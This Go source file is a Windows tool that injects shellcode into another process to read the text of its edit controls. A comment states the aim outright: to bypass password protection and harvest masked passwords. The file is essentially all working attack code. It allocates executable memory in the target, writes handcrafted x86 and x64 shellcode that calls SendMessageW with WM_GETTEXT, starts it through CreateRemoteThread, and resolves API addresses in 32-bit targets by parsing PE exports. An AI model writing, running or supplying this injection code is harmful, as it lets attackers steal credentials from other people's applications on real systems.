package main

import (
	"encoding/binary"
	"fmt"
	"unsafe"

	"golang.org/x/sys/windows"
)

const (
	textBufSize       = 1024
	TH32CS_SNAPMODULE = 0x00000008
	TH32CS_SNAPMODULE32 = 0x00000010
)

// MODULEENTRY32W for enumerating modules
type MODULEENTRY32W struct {
	DwSize        uint32
	Th32ModuleID  uint32
	Th32ProcessID uint32
	GlblcntUsage  uint32
	ProccntUsage  uint32
	ModBaseAddr   uintptr
	ModBaseSize   uint32
	HModule       uintptr
	SzModule      [256]uint16
	SzExePath     [260]uint16
}

// readRemoteEditText injects shellcode into the target process to call
// SendMessageW(hwnd, WM_GETTEXT) from inside, bypassing password protection.
// Detects 32-bit vs 64-bit target and uses appropriate shellcode.
func readRemoteEditText(hwnd windows.HWND) (string, error) {
	// 1. Get target process ID
	var pid uint32
	procGetWindowThreadProcessId.Call(uintptr(hwnd), uintptr(unsafe.Pointer(&pid)))
	if pid == 0 {
		return "", fmt.Errorf("GetWindowThreadProcessId failed")
	}

	// 2. Check if target is 32-bit (WoW64)
	is32bit, err := isProcess32Bit(pid)
	if err != nil {
		return "", fmt.Errorf("arch detect: %v", err)
	}

	// 3. Open target process
	access := uintptr(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION)
	hProcess, _, err := procOpenProcess.Call(access, 0, uintptr(pid))
	if hProcess == 0 {
		return "", fmt.Errorf("OpenProcess: %v", err)
	}
	defer procCloseHandle.Call(hProcess)

	// 4. Resolve SendMessageW address in target process
	var sendMsgAddr uintptr
	if is32bit {
		sendMsgAddr, err = resolveSendMessageW32(pid)
	} else {
		sendMsgAddr, err = resolveSendMessageW64()
	}
	if err != nil {
		return "", fmt.Errorf("resolve SendMessageW: %v", err)
	}

	// 5. Allocate text buffer in target process
	bufBytes := uintptr(textBufSize * 2)
	remoteBuf, _, err := procVirtualAllocEx.Call(hProcess, 0, bufBytes, uintptr(MEM_COMMIT|MEM_RESERVE), uintptr(PAGE_READWRITE))
	if remoteBuf == 0 {
		return "", fmt.Errorf("VirtualAllocEx buf: %v", err)
	}
	defer procVirtualFreeEx.Call(hProcess, remoteBuf, 0, uintptr(MEM_RELEASE))

	// 6. Build shellcode for target architecture
	var shellcode []byte
	if is32bit {
		shellcode = buildShellcode32(uint32(hwnd), uint32(textBufSize), uint32(remoteBuf), uint32(sendMsgAddr))
	} else {
		shellcode = buildShellcode64(uintptr(hwnd), textBufSize, remoteBuf, sendMsgAddr)
	}

	// 7. Write shellcode to target
	codeSize := uintptr(len(shellcode))
	remoteCode, _, err := procVirtualAllocEx.Call(hProcess, 0, codeSize, uintptr(MEM_COMMIT|MEM_RESERVE), uintptr(PAGE_EXECUTE_READWRITE))
	if remoteCode == 0 {
		return "", fmt.Errorf("VirtualAllocEx code: %v", err)
	}
	defer procVirtualFreeEx.Call(hProcess, remoteCode, 0, uintptr(MEM_RELEASE))

	var written uintptr
	ret, _, err := procWriteProcessMemory.Call(hProcess, remoteCode, uintptr(unsafe.Pointer(&shellcode[0])), codeSize, uintptr(unsafe.Pointer(&written)))
	if ret == 0 {
		return "", fmt.Errorf("WriteProcessMemory: %v", err)
	}

	// 8. Execute
	var threadID uint32
	hThread, _, err := procCreateRemoteThread.Call(hProcess, 0, 0, remoteCode, 0, 0, uintptr(unsafe.Pointer(&threadID)))
	if hThread == 0 {
		return "", fmt.Errorf("CreateRemoteThread: %v", err)
	}
	defer procCloseHandle.Call(hThread)

	procWaitForSingleObject.Call(hThread, 5000)

	// 9. Read result
	localBuf := make([]byte, bufBytes)
	var bytesRead uintptr
	ret, _, err = procReadProcessMemory.Call(hProcess, remoteBuf, uintptr(unsafe.Pointer(&localBuf[0])), bufBytes, uintptr(unsafe.Pointer(&bytesRead)))
	if ret == 0 {
		return "", fmt.Errorf("ReadProcessMemory: %v", err)
	}

	utf16Buf := make([]uint16, textBufSize)
	for i := 0; i < textBufSize && i*2+1 < int(bytesRead); i++ {
		utf16Buf[i] = uint16(localBuf[i*2]) | uint16(localBuf[i*2+1])<<8
	}
	return windows.UTF16ToString(utf16Buf), nil
}

// isProcess32Bit checks if a process is running under WoW64 (32-bit on 64-bit OS)
func isProcess32Bit(pid uint32) (bool, error) {
	hProcess, _, err := procOpenProcess.Call(uintptr(PROCESS_QUERY_INFORMATION), 0, uintptr(pid))
	if hProcess == 0 {
		return false, fmt.Errorf("OpenProcess: %v", err)
	}
	defer procCloseHandle.Call(hProcess)

	var isWow64 int32
	ret, _, err := procIsWow64Process.Call(hProcess, uintptr(unsafe.Pointer(&isWow64)))
	if ret == 0 {
		return false, fmt.Errorf("IsWow64Process: %v", err)
	}
	return isWow64 != 0, nil
}

// resolveSendMessageW64 gets SendMessageW address for 64-bit processes.
// System DLLs have the same base address across all processes (per-boot ASLR).
func resolveSendMessageW64() (uintptr, error) {
	namePtr, _ := windows.BytePtrFromString("user32.dll")
	hUser32, _, err := procGetModuleHandleA.Call(uintptr(unsafe.Pointer(namePtr)))
	if hUser32 == 0 {
		return 0, fmt.Errorf("GetModuleHandleA: %v", err)
	}

	procName, _ := windows.BytePtrFromString("SendMessageW")
	addr, _, err := procGetProcAddress.Call(hUser32, uintptr(unsafe.Pointer(procName)))
	if addr == 0 {
		return 0, fmt.Errorf("GetProcAddress: %v", err)
	}
	return addr, nil
}

// resolveSendMessageW32 finds SendMessageW in the 32-bit user32.dll of a WoW64 process.
// Uses CreateToolhelp32Snapshot to find user32.dll base, then parses PE exports.
func resolveSendMessageW32(pid uint32) (uintptr, error) {
	// Snapshot 32-bit modules of the target process
	snap, _, err := procCreateToolhelp32Snapshot.Call(uintptr(TH32CS_SNAPMODULE|TH32CS_SNAPMODULE32), uintptr(pid))
	if snap == 0 || snap == ^uintptr(0) {
		return 0, fmt.Errorf("CreateToolhelp32Snapshot: %v", err)
	}
	defer procCloseHandle.Call(snap)

	var me MODULEENTRY32W
	me.DwSize = uint32(unsafe.Sizeof(me))

	ret, _, err := procModule32FirstW.Call(snap, uintptr(unsafe.Pointer(&me)))
	if ret == 0 {
		return 0, fmt.Errorf("Module32First: %v", err)
	}

	var user32Base uintptr
	for {
		modName := windows.UTF16ToString(me.SzModule[:])
		if modName == "USER32.dll" || modName == "user32.dll" || modName == "User32.dll" {
			user32Base = me.ModBaseAddr
			break
		}
		me.DwSize = uint32(unsafe.Sizeof(me))
		ret, _, _ = procModule32NextW.Call(snap, uintptr(unsafe.Pointer(&me)))
		if ret == 0 {
			break
		}
	}
	if user32Base == 0 {
		return 0, fmt.Errorf("user32.dll not found in target")
	}

	// Open process to read PE export table
	hProcess, _, err := procOpenProcess.Call(uintptr(PROCESS_VM_READ), 0, uintptr(pid))
	if hProcess == 0 {
		return 0, fmt.Errorf("OpenProcess for PE read: %v", err)
	}
	defer procCloseHandle.Call(hProcess)

	// Read PE headers to find export table
	return findExportAddress(hProcess, user32Base, "SendMessageW")
}

// findExportAddress reads a PE's export directory to find a function address.
func findExportAddress(hProcess uintptr, moduleBase uintptr, funcName string) (uintptr, error) {
	// Read DOS header (first 2 bytes = "MZ", e_lfanew at offset 0x3C)
	var lfanew uint32
	readMem(hProcess, moduleBase+0x3C, unsafe.Pointer(&lfanew), 4)

	// For 32-bit PE: export directory RVA is at PE+0x78
	var exportDirRVA, exportDirSize uint32
	readMem(hProcess, moduleBase+uintptr(lfanew)+0x78, unsafe.Pointer(&exportDirRVA), 4)
	readMem(hProcess, moduleBase+uintptr(lfanew)+0x7C, unsafe.Pointer(&exportDirSize), 4)

	if exportDirRVA == 0 {
		return 0, fmt.Errorf("no export directory")
	}

	exportDir := moduleBase + uintptr(exportDirRVA)

	// Read export directory fields
	var numberOfNames, addressOfFunctions, addressOfNames, addressOfNameOrdinals uint32
	readMem(hProcess, exportDir+0x18, unsafe.Pointer(&numberOfNames), 4)
	readMem(hProcess, exportDir+0x1C, unsafe.Pointer(&addressOfFunctions), 4)
	readMem(hProcess, exportDir+0x20, unsafe.Pointer(&addressOfNames), 4)
	readMem(hProcess, exportDir+0x24, unsafe.Pointer(&addressOfNameOrdinals), 4)

	// Search for the function name
	for i := uint32(0); i < numberOfNames; i++ {
		// Read name RVA
		var nameRVA uint32
		readMem(hProcess, moduleBase+uintptr(addressOfNames)+uintptr(i*4), unsafe.Pointer(&nameRVA), 4)

		// Read name string
		nameBuf := make([]byte, 64)
		readMem(hProcess, moduleBase+uintptr(nameRVA), unsafe.Pointer(&nameBuf[0]), 64)
		name := cstring(nameBuf)

		if name == funcName {
			// Get ordinal
			var ordinal uint16
			readMem(hProcess, moduleBase+uintptr(addressOfNameOrdinals)+uintptr(i*2), unsafe.Pointer(&ordinal), 2)

			// Get function RVA
			var funcRVA uint32
			readMem(hProcess, moduleBase+uintptr(addressOfFunctions)+uintptr(ordinal*4), unsafe.Pointer(&funcRVA), 4)

			return moduleBase + uintptr(funcRVA), nil
		}
	}
	return 0, fmt.Errorf("%s not found in exports", funcName)
}

func readMem(hProcess uintptr, addr uintptr, buf unsafe.Pointer, size uintptr) {
	procReadProcessMemory.Call(hProcess, addr, uintptr(buf), size, 0)
}

func cstring(b []byte) string {
	for i, c := range b {
		if c == 0 {
			return string(b[:i])
		}
	}
	return string(b)
}

// buildShellcode64 creates x64 shellcode: SendMessageW(hwnd, WM_GETTEXT, bufSize, buf)
func buildShellcode64(hwnd uintptr, bufSize uintptr, remoteBuf uintptr, sendMsgAddr uintptr) []byte {
	code := []byte{
		0x48, 0x83, 0xEC, 0x28, // sub rsp, 0x28
		0x48, 0xB9, 0, 0, 0, 0, 0, 0, 0, 0, // mov rcx, hwnd
		0xBA, 0x0D, 0x00, 0x00, 0x00, // mov edx, WM_GETTEXT
		0x49, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, // mov r8, bufSize
		0x49, 0xB9, 0, 0, 0, 0, 0, 0, 0, 0, // mov r9, remoteBuf
		0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, // mov rax, sendMsgAddr
		0xFF, 0xD0, // call rax
		0x48, 0x83, 0xC4, 0x28, // add rsp, 0x28
		0xC3, // ret
	}
	binary.LittleEndian.PutUint64(code[6:14], uint64(hwnd))
	binary.LittleEndian.PutUint64(code[21:29], uint64(bufSize))
	binary.LittleEndian.PutUint64(code[31:39], uint64(remoteBuf))
	binary.LittleEndian.PutUint64(code[41:49], uint64(sendMsgAddr))
	return code
}

// buildShellcode32 creates x86 shellcode: SendMessageW(hwnd, WM_GETTEXT, bufSize, buf)
// Uses stdcall convention (callee cleans stack). SendMessageW cleans its 4 args.
func buildShellcode32(hwnd uint32, bufSize uint32, remoteBuf uint32, sendMsgAddr uint32) []byte {
	code := []byte{
		0x68, 0, 0, 0, 0, // push remoteBuf
		0x68, 0, 0, 0, 0, // push bufSize
		0x6A, 0x0D, // push 0x0D (WM_GETTEXT)
		0x68, 0, 0, 0, 0, // push hwnd
		0xB8, 0, 0, 0, 0, // mov eax, sendMsgAddr
		0xFF, 0xD0, // call eax
		0xC2, 0x04, 0x00, // ret 4 (clean up lpParameter from CreateRemoteThread)
	}
	binary.LittleEndian.PutUint32(code[1:5], remoteBuf)
	binary.LittleEndian.PutUint32(code[6:10], bufSize)
	binary.LittleEndian.PutUint32(code[13:17], hwnd)
	binary.LittleEndian.PutUint32(code[18:22], sendMsgAddr)
	return code
}
